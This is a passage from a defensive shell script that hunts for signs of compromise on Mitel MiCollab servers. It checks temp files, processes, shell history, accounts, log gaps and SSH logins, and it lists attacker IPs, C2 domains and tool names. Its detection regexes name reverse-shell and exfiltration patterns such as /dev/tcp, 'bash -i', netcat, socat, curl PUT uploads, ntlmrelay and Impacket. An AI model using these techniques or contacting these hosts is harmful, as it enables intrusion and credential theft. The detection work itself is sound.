find /tmp /var/tmp /dev/shm -xdev -type f 2>/dev/null | grep -Ev "^$OUT" > "$EV/tmp-files.tmp"
grep -E "$IOC_TOOL_FILE_RE" "$EV/tmp-files.tmp" > "$EV/ioc-files.txt"
if [ -s "$EV/ioc-files.txt" ]; then
  finding CRIT IOC-FILE "Actor tool / staging file names (roast*.py, mkccache.py, testcreds*.py, relay_one.exp, relay.py, *_batch_*.tgz)"
  sample "$EV/ioc-files.txt" 15
  while IFS= read -r f; do preserve "$f"; done < "$EV/ioc-files.txt"
else
  finding OK IOC-FILE "No actor tool or staging file names in /tmp"
fi
# [M] Script files directly in /tmp (the check is "cd /tmp; ls *.sh"). A clean
# MSL has none, apart from patch files; a compromised one had dozens.
grep -E '^/(tmp|var/tmp|dev/shm)/[^/]+\.(sh|py|pl|exp)$' "$EV/tmp-files.tmp" \
  | while IFS= read -r f; do printf '%s | %s\n' "$(stat -c '%y %U' -- "$f" | cut -c1-19,36-)" "$f"; done > "$EV/tmp-scripts.txt"
grep -E "$IOC_TMP_SCRIPT_RE" "$EV/tmp-files.tmp" > "$EV/ioc-tmp-scripts.txt"
if [ -s "$EV/ioc-tmp-scripts.txt" ]; then
  finding CRIT TMP-SCRIPTS "Script names found on a compromised MSL server (c2.sh, r*.sh, z*.sh, a_scan.py, i26711_*.py, ssb.py ...): $(wc -l < "$EV/ioc-tmp-scripts.txt")"
  sample "$EV/tmp-scripts.txt" 20
elif [ "$(wc -l < "$EV/tmp-scripts.txt")" -ge 5 ]; then
  finding HIGH TMP-SCRIPTS "$(wc -l < "$EV/tmp-scripts.txt") script files directly in temp directories (a clean MSL has none apart from patch files)"
  sample "$EV/tmp-scripts.txt" 20
elif [ -s "$EV/tmp-scripts.txt" ] && ! grep -Evq '/(lockdown_prep|patcher|update|apply|verify|install|security-[A-Za-z0-9_.-]+)\.sh$' "$EV/tmp-scripts.txt"; then
  finding INFO TMP-SCRIPTS "Only known Mitel patch / helper script names in temp directories (check the dates match your own work)"
  sample "$EV/tmp-scripts.txt" 10
elif [ -s "$EV/tmp-scripts.txt" ]; then
  finding WARN TMP-SCRIPTS "Script files directly in temp directories: check they are patch files"
  sample "$EV/tmp-scripts.txt" 10
else
  finding OK TMP-SCRIPTS "No script files directly in /tmp, /var/tmp or /dev/shm"
fi
sed -E 's/^.* \| //' "$EV/tmp-scripts.txt" | head -n 200 | while IFS= read -r f; do preserve "$f"; done
grep -E '\.tgz$' "$EV/tmp-files.tmp" | grep -Evx -f <(sed 's/[][\.*^$]/\\&/g' "$EV/ioc-files.txt" 2>/dev/null; echo '^$') \
  | while IFS= read -r f; do printf '%s | %s\n' "$(stat -c '%y %U' -- "$f" | cut -c1-19,36-)" "$f"; done > "$EV/tmp-tgz.txt"
[ -s "$EV/tmp-tgz.txt" ] && { finding WARN TMP "Other .tgz archives in temp dirs (the actor staged stolen data as .tgz in /tmp)"; sample "$EV/tmp-tgz.txt" 10; }
grep -Ei "$JDBC_RE" "$EV/tmp-files.tmp" > "$EV/tmp-jdbc.txt"
[ -s "$EV/tmp-jdbc.txt" ] && { finding HIGH TMP "JDBC drivers in temp dirs (the actor's database-dump tooling)"; sample "$EV/tmp-jdbc.txt" 10; while IFS= read -r f; do preserve "$f"; done < "$EV/tmp-jdbc.txt"; }
rm -f "$EV/tmp-files.tmp"
: > "$EV/tools-present.txt"
for t in smbclient ldapsearch expect sshpass; do
  p=$(command -v "$t" 2>/dev/null) || continue
  owner=$(rpm -qf "$p" 2>/dev/null) || owner="NOT OWNED BY ANY PACKAGE"
  echo "$t -> $p ($owner, $(stat -c %y "$p" | cut -c1-16))" >> "$EV/tools-present.txt"
done
working "Searching the disk for Impacket"
find / -xdev \( -path /proc -o -path /sys -o -path "$OUT" \) -prune -o -iname 'impacket*' -print 2>/dev/null | head -n 50 >> "$EV/tools-present.txt"
progress_done
if grep -q 'NOT OWNED\|impacket' "$EV/tools-present.txt"; then
  finding HIGH TOOLS "Tools the actor used (smbclient, ldapsearch, expect, sshpass, Impacket) present and not installed by a package"; sample "$EV/tools-present.txt" 10
elif [ -s "$EV/tools-present.txt" ]; then
  finding INFO TOOLS "Tools the actor used are installed by a package (check they belong on this server)"; sample "$EV/tools-present.txt" 10
fi

#------------------------------------------------------------------------------
# 7. Running processes
#------------------------------------------------------------------------------
section "7. Running processes"
ps -eo pid,ppid,user,lstart,etime,args --sort=start_time > "$EV/processes.txt" 2>/dev/null
: > "$EV/proc-suspicious.txt"
for p in /proc/[0-9]*; do
  pid=${p#/proc/}
  case "$SELF_PIDS" in *" $pid "*) continue ;; esac
  [ "$(awk '/^PPid:/{print $2}' "$p/status" 2>/dev/null)" = "$$" ] && continue
  exe=$(readlink "$p/exe" 2>/dev/null) || continue
  cwd=$(readlink "$p/cwd" 2>/dev/null)
  cmd=$(tr '\0\n' '  ' < "$p/cmdline" 2>/dev/null | cut -c1-300)
  why=""
  echo "$cmd" | grep -Eq "$TOOL_RE" && why+="tool "
  # nohup / while-true loops only count with a network tool in them (monitoring
  # tools such as MobaXterm run "while true; do ... /proc/meminfo" loops)
  echo "$cmd" | grep -Eq "/dev/tcp/|(nohup |while true).*(curl|wget|/dev/tcp|nc |ncat|socat|python|perl|bash -i)|curl .*(-T|PUT)|$IOC_IP_RE|$IOC_DOMAIN_RE|$EGRESS_RE|roast|mkccache|testcreds|relay_one|relay\.py|ntlmrelay|a_scan|i26711_|ssb\.py" && why+="cmdline "
  case "$cwd" in /tmp*|/var/tmp*|/dev/shm*|*pictures*) why+="cwd=$cwd ";; esac
  # [I] The root Node.js backdoor (known folder / script names), the beacon
  # and the actors' servers
  echo "$exe $cmd" | grep -Eq -- "$IR_BACKDOOR_STR|$IR_RAND_DIR_PATH" && why+="backdoor "
  echo "$cmd" | grep -Eq -- "$IR_IP_RE|$IR_DOMAIN_RE|$IR_STR_RE" && why+="cmdline "
  echo "$exe $cmd" | grep -Eq -- "$IR_MINER_RE" && why+="miner "
  [ -n "$why" ] && printf '%s pid=%s user=%s exe=%s :: %s\n' "$why" "$pid" "$(stat -c %U "$p" 2>/dev/null)" "$exe" "$cmd" >> "$EV/proc-suspicious.txt"
done
if [ -s "$EV/proc-suspicious.txt" ]; then
  if grep -Eq '^(tool |cmdline )|cmdline|pictures|backdoor|miner' "$EV/proc-suspicious.txt"; then
    finding CRIT PROC "Processes matching the actors' tooling (the Node.js root backdoor, the xmrig crypto-miner, the .awvc beacon or the actors' servers, smbclient/ldapsearch/expect/sshpass/Impacket, /dev/tcp probes, nohup loops, PUT uploads, or running in a pictures folder)"
  else
    finding WARN PROC "Processes running from temp directories"
  fi
  sample "$EV/proc-suspicious.txt" 15
else
  finding OK PROC "No processes matching the actor's tooling"
fi

#------------------------------------------------------------------------------
# 8. Shell history and accounts
#------------------------------------------------------------------------------
section "8. Shell history and accounts"
: > "$EV/history-hits.txt"; : > "$EV/history-all.txt"
# One history file as "date time | line | command". Bash writes "#<epoch>" before
# each command when HISTTIMEFORMAT was set; zsh writes ": <epoch>:0;command".
# Commands with no timestamp show "no timestamp".
hist_dated() {
  # NUL bytes (a history file cut short by a crash) would make grep call it binary
  tr -d '\000' < "$1" 2>/dev/null | "$AWK" '
    /^#[0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9]?[0-9]?$/ { t=substr($0,2)+0; next }
    /^: [0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9]+:[0-9]+;/ { t=substr($0,3)+0; sub(/^: [0-9]+:[0-9]+;/,"") }
    { printf "%-19s | %5d | %s\n", (t ? strftime("%Y-%m-%d %H:%M:%S",t) : "no timestamp"), NR, $0; t=0 }' 2>/dev/null
}
HIST_FILES=()
for h in /root/.*history /home/*/.*history /home/e-smith/.*history /var/lib/*/.*history /opt/*/.*history; do
  [ -f "$h" ] && [ -s "$h" ] && HIST_FILES+=("$h")
done
for h in "${HIST_FILES[@]+"${HIST_FILES[@]}"}"; do
  hist_dated "$h" > "$EV/history.tmp"
  n=$(wc -l < "$EV/history.tmp"); nt=$(grep -avc '^no timestamp' "$EV/history.tmp")
  first=$(grep -av '^no timestamp' "$EV/history.tmp" | head -n1 | cut -c1-19)
  last=$(grep -av '^no timestamp' "$EV/history.tmp" | tail -n1 | cut -c1-19)
  { echo "==== $h ($n commands, $nt with a timestamp, file modified $(stat -c %y "$h" | cut -c1-19))"
    cat "$EV/history.tmp"; echo; } >> "$EV/history-all.txt"
  grep -aE -- "$CMD_RE" "$EV/history.tmp" | sed "s|^|$h: |" >> "$EV/history-hits.txt"
  say ""
  say "  $h: $n commands, file last written $(stat -c %y "$h" | cut -c1-19)"
  if [ "$nt" -gt 0 ]; then
    say "    timestamps on $nt of them, from $first to $last"
  else
    say "    no timestamps (HISTTIMEFORMAT was not set). Bash writes the history when a session ends,"
    say "    so the newest commands are from the session that ended at the time above."
  fi
  if [ "$HIST_LINES" -eq 0 ] || [ "$n" -le "$HIST_LINES" ]; then
    sed 's/^/    /' "$EV/history.tmp" | cut -c1-300 | tee -a "$REPORT"
  else
    say "    last $HIST_LINES of $n (all of them in evidence/history-all.txt; --history-lines 0 shows all):"
    tail -n "$HIST_LINES" "$EV/history.tmp" | sed 's/^/    /' | cut -c1-300 | tee -a "$REPORT"
  fi
done
rm -f "$EV/history.tmp"
[ ${#HIST_FILES[@]} -eq 0 ] && finding WARN HISTORY "No shell history files found (deleted, or never written): the actor may have cleared them"
say ""
if [ -s "$EV/history-hits.txt" ]; then
  finding HIGH HISTORY "Shell history contains the actor's infrastructure, tools or command patterns"; sample "$EV/history-hits.txt" 15
else
  finding OK HISTORY "No actor indicators in shell history"
fi
for f in /etc/passwd /etc/shadow /etc/group; do
  [ -f "$f" ] || continue
  if [ -n "$SINCE" ]; then
    newer_than_since "$f" && finding WARN ACCOUNT "$f changed since $SINCE ($(stat -c %y "$f" | cut -c1-19)). Accenture: review new accounts."
  else
    finding INFO ACCOUNT "$f last changed $(stat -c %y "$f" | cut -c1-19). Accenture: review new accounts."
  fi
done
# Accounts with a login shell (anything but root and the MSL system accounts needs explaining)
awk -F: '$7 !~ /(nologin|false|sync|shutdown|halt)$/ {print $1" uid="$3" shell="$7" home="$6}' /etc/passwd > "$EV/login-accounts.txt" 2>/dev/null
say "Accounts with a login shell: $(awk '{print $1}' "$EV/login-accounts.txt" | xargs)"
awk -F: '$3==0 && $1!="root"' /etc/passwd > "$EV/uid0.txt" 2>/dev/null
[ -s "$EV/uid0.txt" ] && { finding HIGH ACCOUNT "Extra UID 0 account(s)"; sample "$EV/uid0.txt"; }

#------------------------------------------------------------------------------
# 9. Log tampering: system logs reset, web-shell lines filtered
#------------------------------------------------------------------------------
section "9. Log tampering"
for f in /var/log/messages /var/log/secure /var/log/httpd/access_log /var/log/httpd/error_log; do
  if [ ! -e "$f" ]; then
    finding WARN LOGTAMPER "$f does not exist"
  elif [ ! -s "$f" ]; then
    finding HIGH LOGTAMPER "$f is empty ($(stat -c %y "$f" | cut -c1-19))"
  fi
done
for f in /var/log/messages /var/log/secure; do
  [ -s "$f" ] || continue
  # Rotated copies: secure-YYYYMMDD (EL7) or secure.YYYYMMDDhhmmss (MSL 12)
  fl=$(head -n1 "$f" | cut -c1-40); rot=$(ls -1t "$f"[.-]* 2>/dev/null | head -n1)
  say "$f starts at '$fl'; newest rotated copy: ${rot:-none} $( [ -n "$rot" ] && stat -c %y "$rot" | cut -c1-16)"
done
# Epoch of each syslog line: classic "Oct 29 10:03:20 host ..." (EL7) and
# RFC 5424 / ISO "<86>1 2026-10-29T10:03:20.08+00:00 host ..." (MSL 12)
syslog_epochs() {
  zcat_all "$@" | "$AWK" -v y="$(date +%Y)" -v s="$SINCE_EPOCH" '
    BEGIN{ split("Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec",m," "); for(i=1;i<=12;i++) M[m[i]]=i }
    ($1 in M) { split($3,t,":"); e=mktime(y" "M[$1]" "$2" "t[1]" "t[2]" "t[3]); if (e>systime()+86400) e=mktime((y-1)" "M[$1]" "$2" "t[1]" "t[2]" "t[3]); if (e>=s) print e; next }
    match($0,/[0-9][0-9][0-9][0-9]-[0-9][0-9]-[0-9][0-9]T[0-9][0-9]:[0-9][0-9]:[0-9][0-9]/) && RSTART<=12 {
      d=substr($0,RSTART,19); gsub(/[-T:]/," ",d); e=mktime(d); if (e>=s) print e }'
}
syslog_gaps() {
  syslog_epochs "$@" \
  | sort -n | "$AWK" 'NR>1 && $1-p>=21600 { printf "%s -> %s (%.1f h)\n", strftime("%F %T",p), strftime("%F %T",$1), ($1-p)/3600 } { p=$1 }'
}
MSGS=(); for f in /var/log/messages*; do [ -f "$f" ] && MSGS+=("$f"); done
: > "$EV/gaps-messages.txt"
[ ${#MSGS[@]} -gt 0 ] && syslog_gaps "${MSGS[@]}" > "$EV/gaps-messages.txt"
if [ -s "$EV/gaps-messages.txt" ]; then
  finding HIGH LOGTAMPER "Gaps of 6 hours or more in /var/log/messages inside the window (the actor's privilege escalation reset the system logs)"; sample "$EV/gaps-messages.txt" 10
else
  finding OK LOGTAMPER "No 6h+ gaps in /var/log/messages"
fi
if [ -s "$WEBALL" ]; then
  # Start at the first day with a normal volume (10% of the median day, at
  # least 50 requests): stray lines from old files before the logs really
  # begin are not gaps
  gap_s=$("$AWK" -F'|' -v s="$SINCE_EPOCH" '
    $1!="" && $1>=s { d=strftime("%Y-%m-%d",$1); if (!(d in f)) f[d]=$1; c[d]++ }
    END { n=0; for (d in c) v[++n]=c[d]
          for (i=2;i<=n;i++) { x=v[i]; for (j=i-1;j>=1 && v[j]>x;j--) v[j+1]=v[j]; v[j+1]=x }
          t=(n ? v[int((n+1)/2)]/10 : 0); if (t<50) t=50
          m=""; for (d in c) if (c[d]>=t && (m=="" || f[d]<m)) m=f[d]
          print (m=="" ? s : m) }' "$WEBALL")
  # Boot times: a gap with a reboot in it is downtime, not missing log lines
  last -aiF reboot 2>/dev/null | "$AWK" '$1=="reboot" {
      split("Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec",m," "); for(i=1;i<=12;i++) M[m[i]]=i
      split($7,t,":"); e=mktime($8" "M[$5]" "$6" "t[1]" "t[2]" "t[3]); if (e>0) print e }' > "$EV/boot-times.tmp"
  awk -F'|' -v s="$gap_s" '$1!="" && $1>=s{print $1}' "$WEBALL" | sort -n \
    | "$AWK" -v B="$EV/boot-times.tmp" '
        BEGIN { while ((getline b < B) > 0) boot[++nb]=b+0 }
        NR>1 && $1-p>=21600 {
          why=""; for (i=1;i<=nb;i++) if (boot[i]>=p && boot[i]<=$1+3600) why="  [server rebooted " strftime("%F %T",boot[i]) "]"
          printf "%s -> %s (%.1f h)%s\n", strftime("%F %T",p), strftime("%F %T",$1), ($1-p)/3600, why }
        { p=$1 }' > "$EV/gaps-web.txt"
  rm -f "$EV/boot-times.tmp"
  if grep -qv 'server rebooted' "$EV/gaps-web.txt"; then
    finding WARN LOGTAMPER "Gaps of 6 hours or more in web requests (normal overnight on quiet systems; the actor filtered its web-shell requests)"; sample "$EV/gaps-web.txt" 10
  elif [ -s "$EV/gaps-web.txt" ]; then
    finding INFO LOGTAMPER "Gaps of 6 hours or more in web requests, each with a server reboot in it (downtime)"; sample "$EV/gaps-web.txt" 10
  fi
  "$AWK" -F'|' -v s="$SINCE_EPOCH" '$1!="" && $1>=s{print strftime("%Y-%m-%d %a",$1)}' "$WEBALL" | sort | uniq -c | awk '{printf "        %s %s %7d\n",$2,$3,$1}' > "$EV/web-requests-per-day.txt"
  say "Web requests per day (look for dips, especially from 15 Nov):"
  tee -a "$REPORT" < "$EV/web-requests-per-day.txt"
fi

#------------------------------------------------------------------------------
# 10. MSL security checks [M]: packages, logins, root password logins,
#     "PWD=/etc" entries, Secure shell access
#------------------------------------------------------------------------------
section "10. MSL security checks (logins and SSH access)"
# Lines of every secure log (current and rotated, compressed or not) that match
# an extended regex, inside the hunt window. Handles both date formats.
SECURE_LOGS=(); for f in /var/log/secure*; do [ -f "$f" ] && SECURE_LOGS+=("$f"); done
secure_grep() {  # regex
  [ ${#SECURE_LOGS[@]} -gt 0 ] || return 0
  zcat_all "${SECURE_LOGS[@]}" | grep -E -- "$1" | "$AWK" -v y="$(date +%Y)" -v s="$SINCE_EPOCH" '
    BEGIN{ split("Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec",m," "); for(i=1;i<=12;i++) M[m[i]]=i }
    { e=0
      if ($1 in M) { split($3,t,":"); e=mktime(y" "M[$1]" "$2" "t[1]" "t[2]" "t[3]); if (e>systime()+86400) e=mktime((y-1)" "M[$1]" "$2" "t[1]" "t[2]" "t[3]) }
      else if (match($0,/[0-9][0-9][0-9][0-9]-[0-9][0-9]-[0-9][0-9]T[0-9][0-9]:[0-9][0-9]:[0-9][0-9]/)) { d=substr($0,RSTART,19); gsub(/[-T:]/," ",d); e=mktime(d) }
      if (s==0 || e>=s) print }' | sort -u
}
say "Secure logs     : ${#SECURE_LOGS[@]} file(s): $(printf '%s ' "${SECURE_LOGS[@]+"${SECURE_LOGS[@]}"}")"
[ ${#SECURE_LOGS[@]} -eq 0 ] && finding HIGH LOGINS "No /var/log/secure* files: login history cannot be checked"
TRUSTED=" ${TRUSTED_IPS[*]+"${TRUSTED_IPS[*]}"} "
if [ ${#TRUSTED_IPS[@]} -gt 0 ]; then say "Trusted IPs     : ${TRUSTED_IPS[*]}"; else say "Trusted IPs     : none given (--trusted-ip): every public root login source is flagged"; fi
# Private / loopback / link-local source? (anything else is a public address)
PRIV_RE='^(10\.|127\.|192\.168\.|172\.(1[6-9]|2[0-9]|3[01])\.|169\.254\.|::1$|fe80:|f[cd][0-9a-f][0-9a-f]:)'

# 10.1 Installed MiCollab / PHP / Apache packages (for the record)
rpm -qa 2>/dev/null | grep -Ei 'micollab|php|httpd' | sort > "$EV/packages-micollab-php-httpd.txt"
finding INFO PACKAGES "$(wc -l < "$EV/packages-micollab-php-httpd.txt") MiCollab / PHP / httpd packages listed in evidence/packages-micollab-php-httpd.txt"

# 10.2 Recent logins (last -ai) and failed logins (lastb)
last -aiF 2>/dev/null > "$EV/last.txt"
say "Recent logins (last -ai | head -50) in evidence/last.txt. Expected users: root, admin, reboot."
head -n 50 "$EV/last.txt" | sed 's/^/        /' >> "$REPORT"
awk 'NF && $1 !~ /^(root|admin|reboot|shutdown|wtmp|btmp)$/' "$EV/last.txt" > "$EV/last-unexpected-users.txt"
if [ -s "$EV/last-unexpected-users.txt" ]; then
  finding WARN LOGINS "Logins by users other than root / admin (check they are known)"; sample "$EV/last-unexpected-users.txt" 10
else
  finding OK LOGINS "Only root / admin / reboot in the login history (wtmp)"
fi
awk 'NF && $1=="root" && $NF ~ /^[0-9a-f.:]+$/ {print $NF}' "$EV/last.txt" | grep -Ev "$PRIV_RE|^0\.0\.0\.0$" | sort | uniq -c | sort -rn > "$EV/last-root-public-sources.txt"
lastb -ai 2>/dev/null > "$EV/lastb.txt"
[ -s "$EV/lastb.txt" ] && say "Failed logins (lastb): $(grep -c . "$EV/lastb.txt") lines in evidence/lastb.txt"

# 10.3 Accepted SSH logins, by user, method and source
secure_grep 'sshd.*Accepted [a-z-]+ for ' > "$EV/ssh-accepted.txt"
"$AWK" '{ if (match($0,/Accepted [a-z-]+ for [^ ]+ from [^ ]+/)) { split(substr($0,RSTART,RLENGTH),a," "); print a[4], a[2], a[6] } }' "$EV/ssh-accepted.txt" \
  | sort | uniq -c | sort -rn > "$EV/ssh-accepted-summary.txt"
say "Accepted SSH logins in the window: $(grep -c . "$EV/ssh-accepted.txt") (count user method source):"
sed 's/^/        /' "$EV/ssh-accepted-summary.txt" | head -n 20 | tee -a "$REPORT"
# root password logins from public addresses you did not list as trusted
awk '$2=="root" && $3=="password" {print $4}' "$EV/ssh-accepted-summary.txt" | sort -u | grep -Ev "$PRIV_RE" \
  | while read -r ip; do case "$TRUSTED" in *" $ip "*) ;; *) echo "$ip" ;; esac; done > "$EV/ssh-root-untrusted-public.txt"
if [ -s "$EV/ssh-root-untrusted-public.txt" ]; then
  finding HIGH SSH-ROOT "Root password logins from public addresses not given with --trusted-ip: $(xargs < "$EV/ssh-root-untrusted-public.txt")"
  grep -F -f "$EV/ssh-root-untrusted-public.txt" "$EV/ssh-accepted.txt" > "$EV/ssh-root-untrusted-lines.txt"; sample "$EV/ssh-root-untrusted-lines.txt" 10
else
  finding OK SSH-ROOT "No root password logins from untrusted public addresses"
fi
awk '$2!="root" && $2!="admin"' "$EV/ssh-accepted-summary.txt" > "$EV/ssh-other-users.txt"
[ -s "$EV/ssh-other-users.txt" ] && { finding WARN SSH-USERS "SSH logins for users other than root / admin"; sample "$EV/ssh-other-users.txt" 10; }
# Failed logins: a sustained attack shows as many failures from one source
secure_grep 'sshd.*(Failed password|Invalid user|authentication failure)' > "$EV/ssh-failed.txt"
"$AWK" '{ if (match($0,/ from [0-9a-fA-F.:]+/)) print substr($0,RSTART+6,RLENGTH-6) }' "$EV/ssh-failed.txt" | sort | uniq -c | sort -rn > "$EV/ssh-failed-by-source.txt"
if awk '$1>=20{f=1} END{exit !f}' "$EV/ssh-failed-by-source.txt" 2>/dev/null; then
  finding WARN SSH-FAILED "Sources with 20 or more failed SSH logins (a sustained login attack): $(grep -c . "$EV/ssh-failed.txt") failures in all"
  sample "$EV/ssh-failed-by-source.txt" 10
elif [ -s "$EV/ssh-failed.txt" ]; then
  finding INFO SSH-FAILED "$(grep -c . "$EV/ssh-failed.txt") failed SSH logins (none of 20+ from one source)"
fi

# 10.4 "PWD=/etc" in the secure logs: none on a clean server; many on a
# compromised one
secure_grep 'PWD=/etc' > "$EV/secure-pwd-etc.txt"
if [ -s "$EV/secure-pwd-etc.txt" ]; then
  finding HIGH PWD-ETC "$(wc -l < "$EV/secure-pwd-etc.txt") 'PWD=/etc' entries in the secure logs (none on a clean server; a compromised one had many)"
  sample "$EV/secure-pwd-etc.txt" 10
else
  finding OK PWD-ETC "No 'PWD=/etc' entries in the secure logs"
fi

# 10.5 Server Manager > Security > Remote access > Secure shell access.
# Found changed to "Allow public access (entire Internet)" on compromised servers.
if [ -n "$DB_CMD" ]; then
  ssh_access=$("$DB_CMD" configuration getprop sshd access 2>/dev/null)
  ssh_root=$("$DB_CMD" configuration getprop sshd PermitRootLogin 2>/dev/null)
  ssh_pw=$("$DB_CMD" configuration getprop sshd PasswordAuthentication 2>/dev/null)
  mgmt=$("$DB_CMD" configuration getprop httpd-admin ValidFrom 2>/dev/null)
  say "Secure shell    : access=${ssh_access:-unset} PermitRootLogin=${ssh_root:-unset} PasswordAuthentication=${ssh_pw:-unset}"
  say "Remote management networks (httpd-admin ValidFrom): ${mgmt:-none}"
  case "$ssh_access" in
    public)
      finding HIGH SSH-ACCESS "Secure shell access is 'Allow public access (entire Internet)'. Compromised servers had this changed. Set it back to 'Allow access from trusted and remote management networks' (Server Manager > Security > Remote access)." ;;
    private|"")
      finding OK SSH-ACCESS "Secure shell access is not open to the Internet (${ssh_access:-unset})" ;;
    *)
      finding INFO SSH-ACCESS "Secure shell access: $ssh_access" ;;
  esac
fi

#------------------------------------------------------------------------------
# Summary
#------------------------------------------------------------------------------
section "Summary"
say "Critical: $N_CRIT   High: $N_HIGH   Warning: $N_WARN"
say ""
if [ "$N_CRIT" -gt 0 ]; then
  say "RESULT: INDICATORS OF COMPROMISE FOUND. Treat this server as compromised, and as a possible Active Directory compromise."
  say "  * Do NOT patch, reboot, clean or rebuild yet. Isolate it and take a forensic image first (Accenture: patching or rebuilding can overwrite evidence)."
  say "  * Reset the LDAP connector account and every Kerberoastable service account; rotate administrator, SIP trunk and file-share credentials reachable from the server."
elif [ "$N_HIGH" -gt 0 ]; then
  say "RESULT: SUSPICIOUS. Review every HIGH finding; take a forensic image before changing anything."
elif [ "$N_WARN" -gt 0 ]; then
  say "RESULT: No direct indicators. Review the warnings."
else
  say "RESULT: No indicators found on this host."
fi
cat <<EOF | tee -a "$REPORT"

Checks Accenture recommends that this script cannot do on the MiCollab server:
  1. Upstream logs (reverse proxy / MBG web proxy / WAF), as far back as they go: requests to /awcuser/cgi-bin/
     and /pictures/ that are missing from the MiCollab logs (the actor filtered its web-shell requests
     locally). Run this script again with --log-dir pointing at copies of those logs.
  2. Network / firewall / DNS logs, across ALL egress addresses (uploads left through addresses other
     than MiCollab's own):
       - 204.76.203.204 (from 2026-11-06) and 204.76.203.216 (from 2026-11-12), TCP/443
       - DNS for 204-76-203-204.sslip.io (from 2026-11-08) and freeware-peter-desktop-parker.trycloudflare.com
       - HTTP PUT to /bkup/ (returns 201), downloads from /bkdl/
       - api.ipify.org, ifconfig.me, *.trycloudflare.com, repo1.maven.org from MiCollab
       - HTTPS from MiCollab or the MBG to one unfamiliar host round the clock
       - bursts of hundreds of short HTTPS uploads over several hours
       - TLS certificate SHA-256 $IOC_CERT_SHA256
       - JARM $IOC_JARM (supporting only)
       - [I] 93.152.216.37 (backdoor C2, TCP/443), 192.166.82.47 and 2.27.13.112 (root operators, TCP/8000),
         144.31.215.48, 69.30.202.30 (crypto-miner pool, TCP/18182)
       - [I] 81.90.25.0/24 (root operator and backdoor C2, TCP/443 and 8000), 216.203.20.197 (/cmd /out /beat),
         168.100.9.153 (/f/*.sh, /out), aptinyourhousebaby.shop, hurricanehomeprep.org, public Ethereum RPC nodes (backdoor C2 lookup)
  3. Domain controllers: MiCollab's LDAP connector account authenticating to many domain controllers
     within minutes, LDAPS directory exports, a network logon over an SMB admin share, and bursts of
     RC4 Kerberos service-ticket requests (Kerberoasting).
  4. Server Manager administrator sessions that do not match known administrators.
  5. Backup and line-of-business database servers reachable from MiCollab: unexpected logons, t.cgi in
     a web root, and database dumps.
  6. Server Manager > Security > Remote access: Secure shell access should be "Allow access from trusted
     and remote management networks", not "Allow public access (entire Internet)". Check the remote
     management networks listed there are yours.

Indicators: [A] Accenture APEX Labs, $SOURCE_URL
            [M] MSL security checks (logins, root password logins, PWD=/etc, /tmp scripts, SSH access)
            [I] Incident response on compromised MiCollab servers, Dec 2026 (.awvc beacon, awvhelp.jsp, NuPoint
                installRecordingFile, fake collaboration servers + certificate-name injection, Node.js root backdoor)
EOF

# Pack the evidence
TAR="$OUT.tar.gz"
tar -czf "$TAR" -C "$(dirname "$OUT")" "$(basename "$OUT")" 2>/dev/null && chmod 600 "$TAR"
say ""
say "Report  : $REPORT"
say "Evidence: $EV/   Archive: $TAR"
say "The archive may contain copies of web shells and attacker tools. Handle it as malware; do not open it on a workstation."

if   [ "$N_CRIT" -gt 0 ]; then exit 3
elif [ "$N_HIGH" -gt 0 ]; then exit 2
elif [ "$N_WARN" -gt 0 ]; then exit 1
else exit 0; fi
